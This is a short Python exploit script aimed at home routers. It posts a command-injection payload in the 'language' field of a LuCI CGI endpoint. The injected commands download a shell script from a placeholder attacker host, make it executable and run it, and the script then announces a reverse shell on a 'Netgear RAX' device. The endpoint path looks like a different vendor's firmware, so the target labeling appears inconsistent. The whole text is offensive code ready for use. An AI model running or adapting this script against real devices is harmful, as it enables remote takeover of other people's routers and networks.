#!/usr/bin/env python3
import requests, sys
ip = sys.argv[1]
requests.post(f"http://{ip}/cgi-bin/luci/;stok=/locale?form=language", data={"operation":"write","language":";wget http://YOUR_IP:8000/sh -O /tmp/sh;chmod +x /tmp/sh;/tmp/sh&"}, timeout=3)
print(f"[+] Netgear RAX owned → reverse shell to YOUR_IP")
